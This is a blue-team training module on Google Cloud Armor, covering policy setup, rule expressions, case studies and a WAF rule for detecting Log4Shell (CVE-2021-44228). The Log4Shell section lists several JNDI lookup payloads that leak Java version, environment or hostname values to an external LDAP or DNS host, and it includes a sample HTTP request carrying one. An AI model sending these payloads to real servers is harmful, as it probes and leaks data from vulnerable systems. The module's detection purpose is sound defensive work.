<!-- htb-academy-module: 505 -->

# Introduction to Google Cloud Armor
---

Hello and welcome to our Google Cloud Armor Training for Blue Teams! Today, we're going to explore Google Cloud Armor, a powerful tool that helps keep your web applications safe on Google Cloud Platform (GCP). As the online world changes, it's essential to make sure your applications are secure, and that's where Google Cloud Armor comes in – like a strong guard to protect against different kinds of online threats.


---
#### Why Google Cloud Armor?

Google Cloud Armor isn't just a security tool; it's a complete solution designed to make sure your web applications are safe from all kinds of cyber threats. From preventing big attacks to resolving common issues, Google Cloud Armor helps blue teams keep things secure in an easy way.


#### What's on the Agenda?

#### 1. A Brief Overview of Google Cloud Armor

We'll start by looking at what Google Cloud Armor is and why it's so useful. This part gives us a basic understanding before we go deeper.

#### 2. Google Cloud Armor Basics

Next, we'll go into the basics and learn about the main features and capabilities of Google Cloud Armor. Understanding this is crucial before putting it into practical use.

#### 3. Web Application Firewall (WAF)

Now, we'll talk about WAF – a special part of Google Cloud Armor that helps protect web applications. It serves as an additional layer of security to prevent undesirable events on the web.

#### 4. Setting Up Google Cloud Armor

This part is all about getting things done. We'll walk you through setting up Google Cloud Armor, creating security policies, and preparing everything to ensure security.

#### 5. Case Studies and Real-world Examples

Finally, we'll look at some real stories. We'll see times when Google Cloud Armor has helped. Learning from these stories is important to apply our learnings effectively in real-world scenarios.

#### Let's Learn Together!

So, let's start our journey into Google Cloud Armor and make sure our web applications are safe in this changing online world!


# Brief Overview of Google Cloud Armor
---

Google Cloud Armor helps protect your Google Cloud deployments from a variety of threats, including distributed denial-of-service (DDoS) attacks and application-based attacks such as cross-site scripting (XSS) and SQL injection (SQLi). The tool includes both automated protections and those that require manual configuration. This document provides a broad overview of these capabilities, with some features exclusive to Global External Application Load Balancers and Classic Application Load Balancers.

Safeguard your applications and websites against denial-of-service and web attacks with Google's robust defenses. Benefit from the scale of Google's capabilities, offering Distributed Denial of Service (DDoS) protection and Web Application Firewall (WAF). Detect and counteract attacks specifically targeting your Cloud Load Balancing workloads. Utilize Adaptive Protection, a machine learning-based mechanism, to effectively identify and block Layer 7 DDoS attacks. Address potential risks outlined in the OWASP Top 10 to ensure the security of your workloads, whether they are on-premises or in the cloud. Additionally, implement bot management to prevent fraudulent activity at the edge and seamlessly integrate with reCAPTCHA Enterprise for enhanced security.

Cloud Armor offers enterprise-grade DDoS protection, drawing upon extensive experience in safeguarding critical internet properties such as Google Search, Gmail, and YouTube. It comes with built-in protection against Layer 3 (L3) and Layer 4 (L4) DDoS attacks.

Addressing OWASP Top 10 risks, Cloud Armor offers [predefined rules](https://cloud.google.com/armor/docs/rule-tuning) to effectively mitigate common threats like cross-site scripting (XSS) and SQL injection (SQLi) attacks. The table below presents a comprehensive inventory of preconfigured Web Application Firewall (WAF) rules that can be utilized within a Google Cloud Armor security policy. These rules are originated from [ModSecurity Core Rule Set (CRS](https://github.com/coreruleset/coreruleset) ) versions 3.0 and 3.3.


![](images/module-505-001.png)

(Image Source: https://cloud.google.com/armor/docs/waf-rules )


The OWASP ModSecurity Core Rule Set (CRS) comprises generic attack detection rules designed for use with ModSecurity or compatible web application firewalls. The primary objective of the CRS is to protect web applications against a wide range of attacks, including the OWASP Top Ten, while minimizing the occurrence of false alerts. You can directly use these rules with Cloud Armor.


---
## Key Features


#### Adaptive Protection

Detect and automatically mitigate high-volume Layer 7 DDoS attacks using a locally trained ML system tailored to your applications. Explore further to enhance your understanding of this capability.


#### Hybrid and Multi-cloud

Help protect applications against DDoS or web attacks and enforce Layer 7 security policies, whether your application is deployed on Google Cloud or within a hybrid or multi-cloud architecture.


#### Pre-configured WAF Rules

Utilize out-of-the-box rules aligned with industry standards to mitigate common web application vulnerabilities and enhance protection against the OWASP Top 10. Explore further details in our WAF rules guide. (We already gave details about it.)


#### Bot Management

Provide automated protection for your applications against bots and effectively prevent fraud, both in-line and at the edge, through seamless integration with reCAPTCHA Enterprise. Learn more about this comprehensive security feature.


#### Rate Limiting

Rate-based rules are designed to safeguard your applications by managing a high volume of requests that may overwhelm your instances, preventing access for legitimate users.

In summary, Google Cloud Armor is a powerful tool that helps keep your applications and websites safe from different types of threats. It defends against distributed denial-of-service (DDoS) attacks, as well as vulnerabilities like cross-site scripting (XSS) and SQL injection (SQLi). This tool offers both automatic protection and configurable options you can set up manually.

This part of the module briefly explains what Google Cloud Armor is and its features. `Google Cloud Armor Basics` will be explained in the next part of the module.


# Google Cloud Armor Basics
---

Google Cloud Armor is a security service offered by Google Cloud Platform (GCP) that helps protect applications and websites from various types of cyber threats, such as DDoS (Distributed Denial of Service) attacks and application-layer attacks.


---
## Basics of Google Cloud Armor


#### Overview

`Purpose` : Google Cloud Armor is designed to provide security and protection for applications and services deployed on the Google Cloud Platform.

`Use Cases` : It is commonly used to defend against DDoS attacks, application-layer attacks, and other malicious activities.


#### Key Features

`DDoS Protection` : Google Cloud Armor helps protect against large-scale DDoS attacks by identifying and mitigating malicious traffic.

`Application-Layer Protection` : It offers protection against targeted application-layer attacks, such as SQL injection and cross-site scripting (XSS).

`IP Allowlisting and Blocklisting` : You can configure access control policies to allow or block specific IP addresses.


#### Security Policies

`Security Policies` : Security policies in Google Cloud Armor define the rules and actions to be taken based on incoming traffic.

`Rule Sets` : Security policies consist of rule sets that define conditions and actions. Conditions may include IP address ranges, geolocation, and more.


#### Rules and Actions

`Match Conditions` : Conditions specify criteria for matching incoming traffic, such as IP address ranges, geolocation, or specific HTTP headers.

`Actions` : Once a condition is met, you can define actions to be taken, such as allowing, denying, or rate limiting the traffic.


#### Backend Services and Load Balancers

`Integration` : Google Cloud Armor is often integrated with Google Cloud Load Balancers and backend services.

`Global Load Balancers` : It can be used with Global Load Balancers to provide security at the global level.


#### Logging and Monitoring

`Logging` : Google Cloud Armor provides logging capabilities, allowing you to monitor and analyze traffic patterns and security events.

`Stackdriver Integration` : Logs can be exported to Stackdriver for further analysis and monitoring.


#### Deployment

`Cloud Console` : Google Cloud Armor can be configured and managed through the Google Cloud Console.

`Infrastructure as Code (IaC)` : You can use tools like “Terraform” or “Deployment Manager” to define and deploy Google Cloud Armor configurations.


---
## Setting Up Cloud Armor

Setting up Google Cloud Armor involves several steps. Here's a general guide to help you get started:

1.Access Google Cloud Console. ( https://cloud.google.com/ )

2.Select Your Project.

3.Search for Cloud Armor Policies.


![](images/module-505-011.png)


4.Click create a new policy.


![](images/module-505-010.png)


5.Configure policy details, including a name and description. Also, change the default rule action (Deny default).


![](images/module-505-009.png)


6.Click next step.

7.Create a new example rule.


![](images/module-505-008.png)


This rule blocks requests that contain `/bad_path/` path. In the rule attributes section, we’ll provide more details.

8.Select the rule action and priority. Set it to 0.


![](images/module-505-007.png)


9.Select policy target.


![](images/module-505-006.png)


You need to configure the load balancer service as a target. Please check the official documentation: https://cloud.google.com/iap/docs/load-balancer-howto

10.Click next step.

11.Click create a policy.


![](images/module-505-005.png)


So with these steps, the “letsdefendcloudarmourtest” policy is created.


![](images/module-505-004.png)


![](images/module-505-003.png)


We had prepared a rule to block requests containing “/bad_path/”. During testing, we observed that we received a 403 error.


![](images/module-505-002.png)


For the rule creation, we need to understand rule attributes.


---
## Rule Attributes

`origin.asn:` ASN of the origin sending the request

`origin.ip:`IP address of the origin sending the request

`origin.region_code:`The Unicode country code associated with the origin IP address

`request.method:`The HTTP request method, such as 'GET', 'POST'

`request.headers:` A string-to-string map of the HTTP request headers

`request.path:` The requested HTTP URL path

`request.scheme:` The HTTP URL scheme such as http, https

`request.query:` The HTTP URL query in the format of name1=value&name2=value2. No decoding is performed.


#### Example expressions

#### Example expression matching requests from a specific ASN

```txt
origin.asn == 245
```

#### The request is from the IP range 1.1.1.0/24

```txt
inIpRange(origin.ip, '1.1.1.0/24')
```

#### The request from US and not from IP range 1.1.1.0/24

```txt
origin.region_code == 'US' && !inIpRange(origin.ip, '1.1.1.0/24')
```

#### The following expression uses the “xss-v33-stable” preconfigured WAF rule to mitigate XSS attacks

```txt
evaluatePreconfiguredExpr('xss-v33-stable')
```

You can check WAF rules at the https://cloud.google.com/armor/docs/waf-rules .

For more information about the rule attributes please check the [official support document](https://cloud.google.com/armor/docs/rules-language-reference) .

In conclusion, Google Cloud Armor serves as a robust security service within Google Cloud Platform, offering protection against a variety of cyber threats, including DDoS attacks and application-layer vulnerabilities. The basics of Google Cloud Armor involve understanding its purpose, key features, security policies, rules and actions, integration with backend services and load balancers, logging and monitoring capabilities, and deployment options.

Setting up Google Cloud Armor is a structured process, and the guide provided outlines the steps involved, from accessing the Google Cloud Console to creating and deploying security policies with specific rules. In a practical example, we demonstrated crafting a rule to block requests containing '/bad_path/', resulting in a 403 error during testing.

The guide also introduces rule attributes, illustrating how conditions can be set based on the origin's ASN, IP address, region code, HTTP method, headers, URL path, scheme, and query. Example expressions show how to create conditions, including matching requests from specific ASNs or IP address ranges, filtering requests based on geographic regions, and using preconfigured WAF rules for threat mitigation.

This part of the module explains the use of Google Cloud Armor. In the next part, `Case Studies for Cloud Armor` will be explained.


# Case Studies for Cloud Armor
---

## Scenario 1: DDoS Attack Mitigation


#### Background

An e-commerce website hosted on Google Cloud was targeted by a massive DDoS attack, causing service disruption.


#### Google Cloud Armor Response

`Automatic DDoS Detection` : Google Cloud Armor's automatic DDoS detection identified the attack in real-time, triggering protective measures.

`Traffic Scrubbing` : Incoming traffic was scrubbed to filter out malicious requests, allowing only legitimate traffic to reach the application.

`Scaling Resources` : Autoscaling was used to dynamically add more resources to handle the increased load during the attack.


#### Best Practices

`Continuous Monitoring` : Regularly monitor traffic patterns to quickly detect and respond to abnormal behavior.

`Dynamic Scaling` : Implement auto-scaling to ensure the application can handle sudden spikes in traffic.


---
## Scenario 2: Web Application Attacks


#### Background

A web application suffered from SQL injection and cross-site scripting (XSS) attacks, leading to potential data breaches.


#### Google Cloud Armor Response

`Web Application Firewall (WAF) Rules` : Custom WAF rules were configured to block SQL injection and XSS attempts.

`Regular Rule Updates` : Security policies were regularly updated to include new threat signatures and patterns.

`Logging and Analysis` : Detailed logs were collected to analyze attack patterns and improve security policies.


#### Best Practices

`Regular Rule Updates` : Keep WAF rules up-to-date to defend against emerging threats.

`Log Analysis` : Use detailed logs to analyze attack patterns and adjust security policies accordingly.


---
## Scenario 3: IP Whitelisting and Blacklisting


#### Background

An API server was under constant threat from unauthorized access attempts.


#### Google Cloud Armor Response

`IP Whitelisting` : Only approved IP addresses were allowed to access the API server.

`IP Blacklisting` : Known malicious IP addresses were blacklisted to block malicious traffic.

`Automated IP Threat Intelligence` : Integration with threat intelligence feeds helped automatically update the blacklist based on known threats.


#### Best Practices

`IP Allowlisting/Blocklisting` : Implement strict IP controls based on the principle of least privilege.

`Automated Threat Intelligence` : Use threat intelligence feeds to automate the updating of blocklists.


---
## Scenario 4: Continuous Improvement Post-Incident


#### Background

A security incident revealed vulnerabilities in the application's initial Google Cloud Armor configuration.


#### Google Cloud Armor Response

`Post-Incident Analysis` : Conducted a thorough analysis of the incident to identify weaknesses in the security posture.

`Security Policy Adjustments` : Updated security policies to address the vulnerabilities exposed during the incident.

`User Training` : Provided additional training to the security team to enhance their understanding of emerging threats.


#### Best Practices

`Continuous Improvement` : Treat incidents as learning opportunities and continuously improve security policies.

`Training and Awareness` : Regularly train security teams to stay updated on the latest security threats and best practices.

The scenarios and best practices showcase how Google Cloud Armor effectively handles various security threats, emphasizing the need for proactive security measures. By exploring these examples, you can gain a practical understanding of how Google Cloud Armor is applied in real-world situations. The key takeaways are the adaptability of Google Cloud Armor in addressing different types of threats and the importance of staying ahead of security challenges through proactive measures.

In this part of the module, some case studies for Cloud Armor have been mentioned. In the next part, `Real World Example - Detecting Log4shell with Cloud Armor` will be explained.


# Detecting Log4shell with Cloud Armor
---

## Log4Shell Vulnerability (CVE-2021-44228)

`Affected Software` : The vulnerability primarily affected Apache Log4j, a popular Java-based logging library used in numerous applications and services.

`Vulnerability Type` : Remote Code Execution (RCE)

`Discovery Date` : The vulnerability was publicly disclosed in December 2021.

The Log4Shell vulnerability arises from a flaw in the way Log4j handles user-supplied data, specifically in its processing of JNDI (Java Naming and Directory Interface) lookups. JNDI is a part of the Java platform that allows Java applications to access naming and directory services.

The issue occurs when an attacker can control the input to the logger, which gets interpreted as a JNDI URL. An attacker can craft a malicious log message that triggers a JNDI lookup and results in the execution of arbitrary code on the affected system. Hackers are using these payloads to detect Log4Shell;

```txt
${jndi:ldap://${java:version}.domain/a}
${jndi:ldap://${env:JAVA_VERSION}.domain/a}
${jndi:ldap://${sys:java.version}.domain/a}
${jndi:ldap://${sys:java.vendor}.domain/a}
${jndi:ldap://${hostName}.domain/a}
${jndi:dns://${hostName}.domain}
```

To minimize the impact of this vulnerability, we can utilize the Google Cloud Armor Web Application Firewall (WAF) rule designed to identify and, if desired, prevent potential exploits of “CVE-2021-44228”.


---
## Creating a rule with Cloud Armor

Creating a Web Application Firewall (WAF) rule in Google Cloud Armor to mitigate the Log4Shell vulnerability involves defining conditions that can help detect and block potential exploits. Below is a general guide, but please note that the exact configuration may vary based on your specific environment and needs:

#### 1. Access the Google Cloud Console

Log in to your Google Cloud Console: https://console.cloud.google.com/

#### 2. Navigate to Cloud Armor

In the left-hand navigation menu, go to "Security" and then select "Cloud Armor."

#### 3. Select Your Security Policy

Choose the security policy that you want to modify or create a new one if needed.

#### 4. Edit or Create WAF Rules

Within the selected security policy, find the "Web Application Firewall" section.

Edit the existing WAF configuration or create a new rule if needed.

#### 5. Create Conditions

Define conditions that would help identify potential Log4Shell exploit attempts. This might involve inspecting request payloads, URI paths, or specific headers.

#### Example:

```txt
request.headers['User-Agent'].contains('jndi')
```


![](images/module-505-013.png)


This condition checks for requests containing Log4Shell-like payloads.

#### 6. Set Action for Matching Conditions

Choose the action to take when the defined conditions are met. For Log4Shell mitigation, it's often recommended to block the requests.

#### Example:

Set the action to "Deny" or "Accept" or other options for the defined conditions.


![](images/module-505-012.png)


#### 7. Review and Save

Review your configuration to ensure it accurately reflects your intentions.

Save the changes to apply the new or updated WAF rule.

After saving this rule, we can block potential Log4Shell requests. For example;

#### Request-1

```http
GET /index.php HTTP/1.1
Host: 1.2.3.4
Cache-Control: max-age=0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.93 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
```

This request does not contain any payload and seems like requested by a normal user. So it should pass.


![](images/module-505-014.png)


#### Request-2

```http
GET /index.php HTTP/1.1
Host: 1.2.3.4
Cache-Control: max-age=0
User-Agent: ${jndi:ldap://${java:version}.1.1.1.1/a}
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
```

This request contains a Log4Shell payload so expected behavior is blocking this request.


![](images/module-505-015.png)


As you can see from the screen-shot Cloud Armor successfully blocked the request.

In conclusion, the Log4Shell vulnerability (CVE-2021-44228) is a big problem for systems using Apache Log4j, a popular Java-based logging tool. This vulnerability lets hackers exploit Log4j's weaknesses in handling user-supplied data, specifically in JNDI lookups. By making fake log messages, attackers can make JNDI lookups happen, allowing them to run any code they want on the system.

To lower the risk of Log4Shell causing trouble, organizations can use Google Cloud Armor's Web Application Firewall (WAF). This means making rules that find and stop possible Log4Shell exploits. The steps involve going into the Google Cloud Console, finding Cloud Armor, choosing or making a security policy, and setting WAF rules based on certain conditions. These conditions check requests for Log4Shell-like stuff in payloads, URI paths, or specific headers. If these conditions are met, the WAF can be set to take action, like blocking the requests to stop possible attacks.

The provided guide explains how to achieve this, featuring an example condition that scans for Log4Shell-like payloads in the "User-Agent" header. Typically, the selected action for matching conditions is to "Deny," effectively blocking potentially harmful requests.

By doing this, organizations can better protect their systems from Log4Shell vulnerabilities, making sure that only legitimate requests are permitted. Taking these steps helps improve overall security and prevents unauthorized code from running because of the Log4Shell issue. It's important to keep an eye on things and update security policies regularly to stay on top of new threats and ensure that defenses against vulnerabilities such as Log4Shell remain robust.


